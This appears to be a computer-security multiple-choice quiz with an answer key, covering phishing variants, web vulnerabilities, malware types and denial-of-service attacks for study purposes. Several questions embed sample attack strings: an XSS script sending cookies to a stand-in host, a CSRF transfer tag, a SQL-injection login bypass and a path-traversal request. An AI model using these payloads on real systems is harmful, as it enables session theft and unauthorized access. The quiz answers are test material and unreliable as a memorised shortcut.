# Computer Security — MCQ Set 03: Attacks, web vulnerabilities & malware

> 30 questions · ~15 minutes · write your answers on the line at the bottom, then open the key.

**1.** Several customers type the bank's correct URL into their browsers but land on a fake login page. Investigation finds the ISP's DNS server cache was poisoned. This attack is:
- a) Phishing
- b) Spear phishing
- c) Pharming
- d) Vishing

**2.** An accounts officer receives an email addressed to her by name, referring to a real vendor's pending invoice and asking her to "re-confirm" bank details through a link. This is best described as:
- a) Pharming
- b) Whaling
- c) Spear phishing
- d) Spam

**3.** A phishing email crafted specifically for the bank's Managing Director is called:
- a) Smishing
- b) Pharming
- c) Baiting
- d) Whaling

**4.** A customer receives an SMS saying "Your account is blocked, verify at this link" with a look-alike URL. This is:
- a) Vishing
- b) Bluejacking
- c) Pharming
- d) Smishing

**5.** At an airport, an attacker sets up a Wi-Fi access point with exactly the same SSID as the airport's official free Wi-Fi to capture traffic. This is a(n):
- a) Evil twin attack
- b) War driving
- c) Rogue DHCP attack
- d) Bluesnarfing

**6.** An attacker posts the following as a product review, and it runs in the browser of every user who later views the page:

```html
<script>new Image().src="http://evil.example/steal?c="+document.cookie</script>
```

This is:
- a) Stored (persistent) XSS
- b) SQL injection
- c) CSRF
- d) Directory traversal

**7.** While logged in to internet banking in one tab, a user opens a malicious page that contains:

```html
<img src="https://bank.example/transfer?to=99887766&amount=50000">
```

The browser sends the request with the user's session cookie. This attack is:
- a) Reflected XSS
- b) Cross-Site Request Forgery (CSRF)
- c) Clickjacking
- d) SQL injection

**8.** An attacker types the following into the username field of a login form and gets in without a password:

```
' OR '1'='1' --
```

Which attack is this?
- a) Cross-site scripting
- b) SQL injection
- c) OS command injection
- d) LDAP injection

**9.** The most effective defence against SQL injection is:
- a) HTML-encoding output
- b) Serving the site over HTTPS
- c) Parameterized queries (prepared statements)
- d) Hiding database error messages

**10.** Which is the standard defence against CSRF?
- a) Limiting input field length
- b) An unpredictable anti-CSRF token in each form, plus SameSite cookies
- c) Hashing passwords with bcrypt
- d) Moving the site to port 443

**11.** Setting the HttpOnly flag on a session cookie mainly protects against:
- a) SQL injection
- b) Brute-force login attempts
- c) SYN flood attacks
- d) Theft of the session cookie by JavaScript injected through XSS

**12.** Malware spreads to thousands of PCs on a bank's network by exploiting an SMB vulnerability, without any user opening a file or clicking anything. It is a:
- a) Worm
- b) Virus
- c) Trojan
- d) Logic bomb

**13.** A free "PDF converter" downloaded from the Internet converts files correctly but silently opens a backdoor. It does not copy itself to other machines. It is a:
- a) Trojan
- b) Worm
- c) Virus
- d) Adware

**14.** Malware that modifies the operating system kernel to hide its own files and processes from antivirus and Task Manager, while keeping privileged access, is a:
- a) Adware
- b) Spyware
- c) Worm
- d) Rootkit

**15.** Malware that records every key pressed, capturing passwords and card numbers, is a:
- a) Adware
- b) Ransomware
- c) Keylogger
- d) Logic bomb

**16.** The most effective measure to recover from a ransomware attack without paying is:
- a) Paying the ransom quickly to limit downtime
- b) Keeping regular offline or immutable backups
- c) Disabling the firewall to speed up restoration
- d) Increasing password length

**17.** An attacker sends a huge number of TCP SYN packets with spoofed source addresses and never completes the three-way handshake. This is a:
- a) SYN flood
- b) Smurf attack
- c) Ping of death
- d) Teardrop attack

**18.** A large group of compromised PCs controlled by an attacker through a command-and-control (C&C) server is called a:
- a) Botnet
- b) Darknet
- c) Honeynet
- d) Intranet

**19.** A programmer adds code to the payroll system that deletes all payroll records if his employee ID is ever removed from the HR database. This is a:
- a) Worm
- b) Trojan
- c) Spyware
- d) Logic bomb

**20.** A user on a LAN runs `arp -a` and sees:

```
Interface: 192.168.1.25
  Internet Address      Physical Address
  192.168.1.1           00-1a-2b-3c-4d-5e
  192.168.1.77          00-1a-2b-3c-4d-5e
```

192.168.1.1 is the default gateway. What attack is most likely in progress?
- a) DNS cache poisoning
- b) ARP spoofing (poisoning) for a man-in-the-middle
- c) MAC flooding
- d) DHCP starvation

**21.** Which technique best prevents replay attacks on authentication messages?
- a) Using longer passwords
- b) Using a larger RSA key
- c) Including timestamps or one-time nonces in each message
- d) Compressing messages before sending

**22.** Polymorphic malware changes its code with every infection mainly to evade:
- a) Physical access controls
- b) Firewall port rules
- c) Signature-based antivirus detection
- d) Backup software

**23.** An attacker leaves USB drives labelled "Salary Revision 2027" in the bank's car park, hoping employees will plug them in. This is:
- a) Tailgating
- b) Shoulder surfing
- c) Vishing
- d) Baiting

**24.** The main difference between a virus and a worm is that:
- a) A virus self-propagates over the network, while a worm needs a host file
- b) Only a worm can delete files
- c) A virus attaches to a host file and needs user action to spread, while a worm spreads on its own
- d) Viruses infect only Linux systems

**25.** Which is a defence against buffer overflow exploitation?
- a) Salting passwords
- b) ASLR and stack canaries
- c) Using WPA3
- d) Publishing SPF records

**26.** A web server log shows this request:

```
GET /download?file=../../../../etc/passwd HTTP/1.1
```

The attacker is attempting:
- a) Directory (path) traversal
- b) Cross-site scripting
- c) CSRF
- d) Clickjacking

**27.** ICMP echo requests sent to a network's broadcast address with the victim's IP as the spoofed source, so all hosts reply to the victim, is a:
- a) SYN flood
- b) Ping of death
- c) Teardrop attack
- d) Smurf attack

**28.** A botnet of 2,000 infected hosts each sends 5 Mbps of junk traffic to a bank's web server. What is the total attack traffic?
- a) 1 Gbps
- b) 10 Gbps
- c) 100 Gbps
- d) 400 Mbps

**29.** Attackers compromise the website of a banking industry association that many bank employees visit regularly, so visitors' PCs get infected. This is a:
- a) Pharming attack
- b) Whaling attack
- c) Watering hole attack
- d) Typosquatting attack

**30.** An attacker loads the bank's "Confirm transfer" page in an invisible iframe placed over a "Claim your prize" button on his own site. This is:
- a) Clickjacking
- b) CSRF
- c) Pharming
- d) Session fixation

---

**My answers:**

---

## Answer key

<details>
<summary>Open only after answering</summary>

| Q | Ans | Why |
|---|---|---|
| 1 | c | Correct URL typed but redirected via poisoned DNS/hosts file = pharming |
| 2 | c | Personalised, targeted phishing = spear phishing (whaling is reserved for senior executives) |
| 3 | d | Spear phishing aimed at top executives = whaling |
| 4 | d | SMS phishing = smishing; voice = vishing |
| 5 | a | Rogue AP impersonating a legitimate SSID = evil twin |
| 6 | a | Script is saved on the server and runs for every viewer = stored XSS |
| 7 | b | Forged request rides on the victim's authenticated session = CSRF |
| 8 | b | Input closes the quote, adds an always-true condition and comments out the rest of the SQL |
| 9 | c | Prepared statements keep data separate from SQL code; the other options don't stop injection |
| 10 | b | Attacker's page can't know the secret token; SameSite stops cross-site cookie sending |
| 11 | d | HttpOnly cookies are not readable by `document.cookie`, limiting XSS cookie theft |
| 12 | a | Self-propagating over the network without user action = worm (e.g., WannaCry over SMB) |
| 13 | a | Disguised as useful software and does not replicate = trojan |
| 14 | d | Hides itself and keeps privileged access = rootkit |
| 15 | c | Records keystrokes = keylogger |
| 16 | b | Clean offline/immutable backups allow restore; online backups may be encrypted too |
| 17 | a | Half-open connections fill the server's backlog; defence: SYN cookies |
| 18 | a | Compromised "zombies" + C&C = botnet |
| 19 | d | Malicious code that fires when a condition is met = logic bomb |
| 20 | b | Gateway IP maps to the same MAC as another host → that host poisoned ARP caches to sit in the middle |
| 21 | c | Fresh nonce/timestamp makes a captured message invalid when re-sent |
| 22 | c | Changing code changes its signature, defeating pattern matching; behaviour-based detection helps |
| 23 | d | Infected media used as bait = baiting |
| 24 | c | Virus needs a host and user action; worm is standalone and self-propagating |
| 25 | b | ASLR randomises addresses; canaries detect stack overwrite (DEP/NX also helps) |
| 26 | a | `../` sequences try to escape the web root = path traversal |
| 27 | d | Broadcast amplification of ICMP replies = Smurf |
| 28 | b | 2,000 × 5 Mbps = 10,000 Mbps = 10 Gbps |
| 29 | c | Infecting a site the target group frequents = watering hole |
| 30 | a | UI redress with a hidden frame = clickjacking; defence: X-Frame-Options / CSP frame-ancestors |

</details>
